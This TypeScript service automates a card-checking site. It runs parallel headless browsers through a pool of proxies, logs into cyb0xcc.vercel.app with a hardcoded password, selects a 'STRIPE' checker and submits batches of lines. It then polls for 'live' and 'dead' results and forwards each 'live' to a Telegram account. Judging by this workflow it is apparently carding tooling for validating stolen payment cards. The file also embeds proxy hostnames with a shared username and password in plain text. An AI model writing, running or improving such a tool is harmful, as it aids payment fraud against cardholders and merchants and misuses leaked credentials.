/**
 * Checker Service — runs up to 4 parallel Playwright sessions against
 * cyb0xcc.vercel.app, each with its own proxy from a pool.
 * Lives are forwarded to Telegram Saved Messages and stored in the DB.
 */

import { chromium, Browser } from "playwright";
import { db } from "@workspace/db";
import {
  checkerSlotsTable,
  checkerSessionsTable,
  proxyPoolTable,
  batchLinesTable,
  telegramSessionsTable,
} from "@workspace/db";
import { eq, desc, asc, ne } from "drizzle-orm";
import { TelegramClient } from "telegram";
import { StringSession } from "telegram/sessions/index.js";
import { logger } from "./logger.js";
import { getApiCredentials, decryptSession } from "./pipelineService.js";

// ── Constants ──────────────────────────────────────────────────────────────
const SITE_URL  = "https://cyb0xcc.vercel.app";
const SITE_PASS = "CYB0X2026";
const MAX_SLOTS = 4;
const POLL_MS   = 2_000;

// ── Builtin proxy list (seeded on first startup) ───────────────────────────
const BUILTIN_PROXIES = [
  "px015601.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px031901.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px014004.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px022505.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px032004.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px043004.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px870303.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px051003.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px591801.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px032002.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px043006.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px043005.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px022507.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
  "px490701.pointtoserver.com:10780:purevpn0s12153504:1LTpwxbCJbEdXo",
];

// ── Types ──────────────────────────────────────────────────────────────────

export interface SlotState {
  slotId: number;
  name: string;
  status: "idle" | "running" | "error" | "stopping";
  proxyServer: string | null;
  proxyUsername: string | null;
  proxyLabel: string | null;
  currentBatchId: number | null;
  currentSessionId: number | null;
  lives: number;
  dies: number;
  unknown: number;
  checked: number;
  total: number;
  error: string | null;
  startedAt: number | null;
}

interface ParsedProxy {
  server: string;        // "http://host:port"
  username: string | null;
  password: string | null;
  label: string;         // original raw line for display
}

interface QueuedBatch {
  batchId: number;
  lines: string[];
}

// ── In-memory state ────────────────────────────────────────────────────────

const slots: Map<number, SlotState> = new Map();
const queue: QueuedBatch[] = [];
let browser: Browser | null = null;
let browserLaunching = false;

// In-memory proxy pool (loaded from DB, kept in sync)
let proxyPool: Array<{ id: number; label: string; server: string; username: string | null; password: string | null; failCount: number; active: string }> = [];

// Which proxy IDs are currently in use by a slot (slotId → proxyId)
const slotProxyMap: Map<number, number> = new Map();

function defaultSlot(slotId: number): SlotState {
  return {
    slotId,
    name: `Worker ${slotId}`,
    status: "idle",
    proxyServer: null,
    proxyUsername: null,
    proxyLabel: null,
    currentBatchId: null,
    currentSessionId: null,
    lives: 0, dies: 0, unknown: 0,
    checked: 0, total: 0,
    error: null,
    startedAt: null,
  };
}

for (let i = 1; i <= MAX_SLOTS; i++) slots.set(i, defaultSlot(i));

// ── Proxy parsing ──────────────────────────────────────────────────────────

/**
 * Parses any common proxy format into a normalised ParsedProxy.
 *
 * Supported formats:
 *   host:port:user:pass           ← their format
 *   host:port                     ← no auth
 *   user:pass@host:port           ← no protocol
 *   http://user:pass@host:port
 *   https://user:pass@host:port
 *   socks5://user:pass@host:port
 */
export function parseProxyLine(raw: string): ParsedProxy | null {
  const trimmed = raw.trim();
  if (!trimmed || trimmed.startsWith("#")) return null;

  // ── URL format (http://, https://, socks5://) ──────────────────────────
  if (/^(https?|socks5):\/\//i.test(trimmed)) {
    try {
      const url = new URL(trimmed);
      const protocol = url.protocol.replace(":", "");
      const scheme   = protocol === "socks5" ? "socks5" : "http";
      const server   = `${scheme}://${url.hostname}:${url.port}`;
      return {
        server,
        username: url.username || null,
        password: url.password || null,
        label:    trimmed,
      };
    } catch {
      return null;
    }
  }

  // ── user:pass@host:port ───────────────────────────────────────────────
  if (trimmed.includes("@")) {
    const atIdx   = trimmed.lastIndexOf("@");
    const auth    = trimmed.slice(0, atIdx);
    const hostPart = trimmed.slice(atIdx + 1);
    const colonIdx = auth.indexOf(":");
    const user    = colonIdx >= 0 ? auth.slice(0, colonIdx) : auth;
    const pass    = colonIdx >= 0 ? auth.slice(colonIdx + 1) : null;
    return {
      server:   `http://${hostPart}`,
      username: user || null,
      password: pass,
      label:    trimmed,
    };
  }

  // ── Colon-split: host:port:user:pass  OR  host:port ───────────────────
  const parts = trimmed.split(":");
  if (parts.length === 4) {
    const [host, port, user, pass] = parts;
    return {
      server:   `http://${host}:${port}`,
      username: user!,
      password: pass!,
      label:    trimmed,
    };
  }
  if (parts.length === 2) {
    return {
      server:   `http://${parts[0]}:${parts[1]}`,
      username: null,
      password: null,
      label:    trimmed,
    };
  }

  return null; // unrecognised
}

// ── Proxy pool helpers ─────────────────────────────────────────────────────

/** Get next available proxy, preferring ones NOT currently used by other slots
 *  and with lowest failCount. Pass an exclude list for retry logic. */
function pickProxy(excludeServers: string[] = []): typeof proxyPool[number] | null {
  const active = proxyPool.filter((p) => p.active === "yes" && !excludeServers.includes(p.server));
  if (active.length === 0) return null;
  // Sort: least-used slots first (by slotProxyMap), then by failCount
  const usedIds = new Set(slotProxyMap.values());
  const preferUnused = active.filter((p) => !usedIds.has(p.id));
  const pool = preferUnused.length > 0 ? preferUnused : active;
  pool.sort((a, b) => a.failCount - b.failCount);
  return pool[0]!;
}

async function markProxyFailed(proxyId: number): Promise<void> {
  await db
    .update(proxyPoolTable)
    .set({ failCount: (proxyPool.find((p) => p.id === proxyId)?.failCount ?? 0) + 1 })
    .where(eq(proxyPoolTable.id, proxyId));

  const entry = proxyPool.find((p) => p.id === proxyId);
  if (entry) entry.failCount += 1;
}

// ── Browser management ─────────────────────────────────────────────────────

async function ensureBrowser(): Promise<Browser> {
  if (browser && browser.isConnected()) return browser;
  if (browserLaunching) {
    const deadline = Date.now() + 30_000;
    while (browserLaunching && Date.now() < deadline) await sleep(500);
    if (browser && browser.isConnected()) return browser;
    throw new Error("Browser launch timed out");
  }

  if (!process.env["PLAYWRIGHT_BROWSERS_PATH"]) {
    process.env["PLAYWRIGHT_BROWSERS_PATH"] = "/home/runner/.cache/ms-playwright";
  }

  browserLaunching = true;
  try {
    browser = await chromium.launch({
      headless: true,
      args: ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage", "--disable-gpu", "--single-process"],
    });
    logger.info("Checker: Chromium launched");
    return browser;
  } finally {
    browserLaunching = false;
  }
}

function sleep(ms: number) { return new Promise<void>((r) => setTimeout(r, ms)); }

// ── Core automation ────────────────────────────────────────────────────────

async function runCheckerSession(
  slotId: number,
  sessionId: number,
  lines: string[],
  proxyEntry: typeof proxyPool[number] | null,
  triedServers: string[] = [],
): Promise<void> {
  const slot = slots.get(slotId)!;

  // Build context options
  const b = await ensureBrowser();
  const ctxOpts: Parameters<Browser["newContext"]>[0] = {
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
  };
  if (proxyEntry) {
    ctxOpts.proxy = {
      server:   proxyEntry.server,
      ...(proxyEntry.username ? { username: proxyEntry.username } : {}),
      ...(proxyEntry.password ? { password: proxyEntry.password } : {}),
    };
    slotProxyMap.set(slotId, proxyEntry.id);
    // Update in-memory slot display
    slots.set(slotId, { ...slots.get(slotId)!, proxyServer: proxyEntry.server, proxyLabel: proxyEntry.label, proxyUsername: proxyEntry.username });
  }

  const ctx  = await b.newContext(ctxOpts);
  const page = await ctx.newPage();
  const sentLives = new Set<string>();

  try {
    // ── Login ────────────────────────────────────────────────────────────
    logger.info({ slotId, sessionId, proxy: proxyEntry?.label ?? "direct" }, "Checker: navigating");
    await page.goto(SITE_URL, { waitUntil: "networkidle", timeout: 30_000 });

    await page.fill('input[type="password"], input[placeholder*="Password" i]', SITE_PASS);
    await page.click('button:has-text("UNLOCK"), button:has-text("Unlock")');
    await page.waitForLoadState("networkidle", { timeout: 15_000 });
    logger.info({ slotId }, "Checker: logged in");

    // ── STRIPE ───────────────────────────────────────────────────────────
    await page.waitForSelector(':is(button, div, a):has-text("STRIPE")', { timeout: 15_000 });
    await page.click(':is(button, div, a):has-text("STRIPE")');
    await page.waitForLoadState("networkidle", { timeout: 10_000 });
    logger.info({ slotId }, "Checker: STRIPE clicked");

    // ── Upload / paste ───────────────────────────────────────────────────
    const content   = lines.join("\n");
    const fileInput = page.locator('input[type="file"]').first();
    if (await fileInput.count() > 0) {
      await fileInput.setInputFiles({ name: `session_${sessionId}.txt`, mimeType: "text/plain", buffer: Buffer.from(content) });
    } else {
      await page.locator("textarea").first().fill(content);
    }

    // ── Start ────────────────────────────────────────────────────────────
    await page.click(':is(button):has-text("Start"), :is(button):has-text("Start Checking"), :is(button):has-text("CHECK")');
    logger.info({ slotId }, "Checker: started");

    await db.update(checkerSessionsTable).set({ status: "running", startedAt: new Date(), totalCount: lines.length })
      .where(eq(checkerSessionsTable.id, sessionId));

    Object.assign(slots.get(slotId)!, { total: lines.length, checked: 0, lives: 0, dies: 0, unknown: 0 });

    // ── Poll ─────────────────────────────────────────────────────────────
    while (slots.get(slotId)!.status === "running") {
      await sleep(POLL_MS);
      if (page.isClosed()) throw new Error("Page closed unexpectedly");

      const livesText   = await getBoxText(page, "live", "Live", "Lives");
      const diesText    = await getBoxText(page, "die", "Dead", "Dies");
      const unknownText = await getBoxText(page, "unknown", "Error", "Unknown");

      const livesLines   = parseBoxLines(livesText);
      const diesLines    = parseBoxLines(diesText);
      const unknownLines = parseBoxLines(unknownText);

      const s = slots.get(slotId)!;
      s.lives   = livesLines.length;
      s.dies    = diesLines.length;
      s.unknown = unknownLines.length;
      s.checked = s.lives + s.dies + s.unknown;

      const newLives = livesLines.filter((l) => !sentLives.has(l));
      if (newLives.length > 0) {
        for (const l of newLives) sentLives.add(l);
        await sendLivesToSavedMessages(newLives, slotId, sessionId);
      }

      await db.update(checkerSessionsTable).set({
        livesCount: s.lives, diesCount: s.dies, unknownCount: s.unknown,
        checkedCount: s.checked, livesData: JSON.stringify([...sentLives]),
      }).where(eq(checkerSessionsTable.id, sessionId));

      if (await isCheckerDone(page)) {
        logger.info({ slotId, lives: s.lives, dies: s.dies }, "Checker: done");
        break;
      }
    }

    // ── Finalize ─────────────────────────────────────────────────────────
    const s = slots.get(slotId)!;
    await db.update(checkerSessionsTable).set({
      status: "done", completedAt: new Date(),
      livesCount: s.lives, diesCount: s.dies, unknownCount: s.unknown,
      checkedCount: s.checked, livesData: JSON.stringify([...sentLives]),
    }).where(eq(checkerSessionsTable.id, sessionId));

  } catch (err) {
    const msg = String(err);
    const isProxyError = /proxy|ECONNREFUSED|tunnel|ERR_PROXY|net::/i.test(msg);
    logger.error({ err, slotId, sessionId, isProxyError }, "Checker session failed");

    if (isProxyError && proxyEntry) {
      // Mark proxy failed and retry with backup
      await markProxyFailed(proxyEntry.id);
      slotProxyMap.delete(slotId);
      await ctx.close().catch(() => {});

      const tried = [...triedServers, proxyEntry.server];
      const backup = pickProxy(tried);

      if (backup) {
        logger.info({ slotId, backup: backup.label }, "Checker: retrying with backup proxy");
        await db.update(checkerSessionsTable).set({ errorMessage: `Proxy fail → retrying: ${backup.label}` })
          .where(eq(checkerSessionsTable.id, sessionId));
        return runCheckerSession(slotId, sessionId, lines, backup, tried);
      }
      logger.warn({ slotId }, "Checker: no backup proxy — giving up");
    }

    // Non-proxy error or no backup — mark session error
    const s = slots.get(slotId);
    if (s) s.error = msg;
    await db.update(checkerSessionsTable).set({ status: "error", completedAt: new Date(), errorMessage: msg })
      .where(eq(checkerSessionsTable.id, sessionId));
    throw err;

  } finally {
    try { await ctx.close(); } catch { /* ignore */ }
    slotProxyMap.delete(slotId);

    const prev = slots.get(slotId);
    if (prev) {
      slots.set(slotId, { ...prev, status: "idle", currentBatchId: null, currentSessionId: null, startedAt: null });
    }
    setTimeout(() => drainQueue(), 500);
  }
}

// ── Page helpers ───────────────────────────────────────────────────────────

async function getBoxText(page: any, ...keywords: string[]): Promise<string> {
  for (const kw of keywords) {
    try {
      for (const sel of [
        `[class*="${kw}" i] textarea`,
        `[class*="${kw}" i] pre`,
        `div:has(> :is(h2,h3,h4,span,label):has-text("${kw}")) textarea`,
        `div:has(> :is(h2,h3,h4,span,label):has-text("${kw}")) pre`,
      ]) {
        const el = page.locator(sel).first();
        if (await el.count() > 0) {
          const t = await el.textContent({ timeout: 2_000 }).catch(() => "");
          if (t?.trim()) return t.trim();
        }
      }
      // fallback: parent of heading
      const heading = page.getByText(new RegExp(`^${kw}`, "i")).first();
      if (await heading.count() > 0) {
        const area = heading.locator("xpath=ancestor::div[1]").locator("textarea, pre").first();
        if (await area.count() > 0) {
          const t = await area.textContent({ timeout: 2_000 }).catch(() => "");
          if (t?.trim()) return t.trim();
        }
      }
    } catch { /* next keyword */ }
  }
  return "";
}

function parseBoxLines(text: string): string[] {
  return text.split("\n").map((l) => l.trim()).filter((l) => l.length > 0 && /[\d|@]/.test(l));
}

async function isCheckerDone(page: any): Promise<boolean> {
  try {
    if (await page.locator(':is(button):has-text("Done"), :is(button):has-text("Finished"), [class*="done" i]').count() > 0) return true;
    const prog = await page.locator('[class*="progress" i]').first().textContent({ timeout: 1_000 }).catch(() => "");
    if (/100\s*%/.test(prog ?? "")) return true;
  } catch { /* ignore */ }
  return false;
}

async function sendLivesToSavedMessages(lives: string[], slotId: number, sessionId: number): Promise<void> {
  try {
    const [session] = await db.select().from(telegramSessionsTable).orderBy(desc(telegramSessionsTable.id)).limit(1);
    if (!session) { logger.warn("Checker: no Telegram session"); return; }

    const { apiId, apiHash } = getApiCredentials();
    const client = new TelegramClient(new StringSession(decryptSession(session.sessionString)), apiId, apiHash, { connectionRetries: 3 });
    await client.connect();
    try {
      await (client as any).sendMessage("me", {
        message: `🟢 LIVES (Slot ${slotId} · Session #${sessionId})\n\n${lives.join("\n")}`,
      });
      logger.info({ slotId, count: lives.length }, "Checker: lives sent to Saved Messages");
    } finally {
      await client.disconnect().catch(() => {});
    }
  } catch (err) {
    logger.error({ err }, "Checker: send lives failed");
  }
}

// ── Queue management ───────────────────────────────────────────────────────

function findIdleSlot(): number | null {
  for (const [id, s] of slots) if (s.status === "idle") return id;
  return null;
}

async function drainQueue(): Promise<void> {
  while (queue.length > 0) {
    const slotId = findIdleSlot();
    if (slotId === null) break;
    const item = queue.shift()!;
    await assignToSlot(slotId, item);
  }
}

async function assignToSlot(slotId: number, item: QueuedBatch): Promise<void> {
  const slot = slots.get(slotId)!;

  // Load manual slot proxy override first
  const [cfg] = await db.select().from(checkerSlotsTable).where(eq(checkerSlotsTable.slotId, slotId)).limit(1);
  let proxyEntry: typeof proxyPool[number] | null = null;

  if (cfg?.proxyServer) {
    // Slot has a manually pinned proxy — wrap it as a pool entry
    proxyEntry = { id: -slotId, label: cfg.proxyServer, server: cfg.proxyServer, username: cfg.proxyUsername ?? null, password: cfg.proxyPassword ?? null, failCount: 0, active: "yes" };
  } else {
    // Pick from pool (prefer unused slot)
    proxyEntry = pickProxy();
  }

  const [sess] = await db.insert(checkerSessionsTable).values({
    slotId, batchId: item.batchId || null, status: "pending", totalCount: item.lines.length,
  }).returning();

  slots.set(slotId, {
    ...slot, status: "running",
    currentBatchId: item.batchId ?? null, currentSessionId: sess!.id,
    startedAt: Date.now(), lives: 0, dies: 0, unknown: 0, checked: 0, total: item.lines.length, error: null,
    proxyServer: proxyEntry?.server ?? null, proxyLabel: proxyEntry?.label ?? null, proxyUsername: proxyEntry?.username ?? null,
  });

  logger.info({ slotId, sessionId: sess!.id, proxy: proxyEntry?.label ?? "direct" }, "Checker: assigned");

  void runCheckerSession(slotId, sess!.id, item.lines, proxyEntry).catch((err) => {
    logger.error({ err, slotId }, "Checker: fatal session error");
  });
}

// ── Public API ─────────────────────────────────────────────────────────────

export async function queueBatchForChecking(batchId: number): Promise<void> {
  const lines = await db.select().from(batchLinesTable).where(eq(batchLinesTable.batchId, batchId));
  if (lines.length === 0) throw new Error("Batch has no lines");
  queue.push({ batchId, lines: lines.map((l) => l.content) });
  await drainQueue();
}

export async function queueLinesForChecking(lines: string[]): Promise<void> {
  if (lines.length === 0) throw new Error("No lines");
  queue.push({ batchId: 0, lines });
  await drainQueue();
}

export function stopSlot(slotId: number): void {
  const s = slots.get(slotId);
  if (s?.status === "running") slots.set(slotId, { ...s, status: "stopping" });
}

export function getCheckerStatus(): { slots: SlotState[]; queueLength: number } {
  return { slots: [...slots.values()].sort((a, b) => a.slotId - b.slotId), queueLength: queue.length };
}

export async function updateSlotProxy(slotId: number, proxyServer: string | null, proxyUsername: string | null, proxyPassword: string | null, name?: string): Promise<void> {
  const existing = await db.select().from(checkerSlotsTable).where(eq(checkerSlotsTable.slotId, slotId)).limit(1);
  if (existing.length > 0) {
    await db.update(checkerSlotsTable).set({ proxyServer, proxyUsername, proxyPassword, ...(name ? { name } : {}), updatedAt: new Date() }).where(eq(checkerSlotsTable.slotId, slotId));
  } else {
    await db.insert(checkerSlotsTable).values({ slotId, name: name ?? `Worker ${slotId}`, proxyServer, proxyUsername, proxyPassword });
  }
  const s = slots.get(slotId);
  if (s) slots.set(slotId, { ...s, proxyServer, proxyUsername, ...(name ? { name } : {}) });
}

/** Bulk-import proxy lines (any format). Returns { added, skipped }. */
export async function importProxies(rawLines: string[]): Promise<{ added: number; skipped: number; errors: string[] }> {
  let added = 0, skipped = 0;
  const errors: string[] = [];

  for (const raw of rawLines) {
    const parsed = parseProxyLine(raw);
    if (!parsed) { skipped++; continue; }

    // Skip duplicates (same server)
    const exists = proxyPool.find((p) => p.server === parsed.server);
    if (exists) { skipped++; continue; }

    try {
      const [row] = await db.insert(proxyPoolTable).values({
        label:    parsed.label,
        server:   parsed.server,
        username: parsed.username,
        password: parsed.password,
      }).returning();

      if (row) {
        proxyPool.push({ id: row.id, label: row.label, server: row.server, username: row.username ?? null, password: row.password ?? null, failCount: 0, active: "yes" });
        added++;
      }
    } catch (err) {
      errors.push(`${raw}: ${String(err)}`);
      skipped++;
    }
  }
  return { added, skipped, errors };
}

export async function getProxyPool() {
  return db.select().from(proxyPoolTable).orderBy(asc(proxyPoolTable.createdAt));
}

export async function deleteProxy(id: number): Promise<void> {
  await db.delete(proxyPoolTable).where(eq(proxyPoolTable.id, id));
  proxyPool = proxyPool.filter((p) => p.id !== id);
}

export async function resetProxyFailCount(id: number): Promise<void> {
  await db.update(proxyPoolTable).set({ failCount: 0 }).where(eq(proxyPoolTable.id, id));
  const p = proxyPool.find((e) => e.id === id);
  if (p) p.failCount = 0;
}

export async function getCheckerSessions(limit = 20) {
  return db.select().from(checkerSessionsTable).orderBy(desc(checkerSessionsTable.createdAt)).limit(limit);
}

export async function initCheckerSlots(): Promise<void> {
  try {
    // Load slot configs
    const configs = await db.select().from(checkerSlotsTable);
    for (const cfg of configs) {
      const s = slots.get(cfg.slotId);
      if (s) slots.set(cfg.slotId, { ...s, name: cfg.name, proxyServer: cfg.proxyServer ?? null, proxyUsername: cfg.proxyUsername ?? null });
    }

    // Load proxy pool
    const rows = await db.select().from(proxyPoolTable).orderBy(asc(proxyPoolTable.createdAt));
    proxyPool = rows.map((r) => ({ id: r.id, label: r.label, server: r.server, username: r.username ?? null, password: r.password ?? null, failCount: r.failCount, active: r.active }));

    // Seed builtin proxies if pool is empty
    if (proxyPool.length === 0) {
      logger.info("Checker: seeding builtin proxy list");
      const result = await importProxies(BUILTIN_PROXIES);
      logger.info(result, "Checker: proxies seeded");
    }

    logger.info({ slots: configs.length, proxies: proxyPool.length }, "Checker: init complete");
  } catch (err) {
    logger.warn({ err }, "Checker: init failed (non-fatal)");
  }
}

export async function shutdownChecker(): Promise<void> {
  if (browser) { await browser.close().catch(() => {}); browser = null; }
}
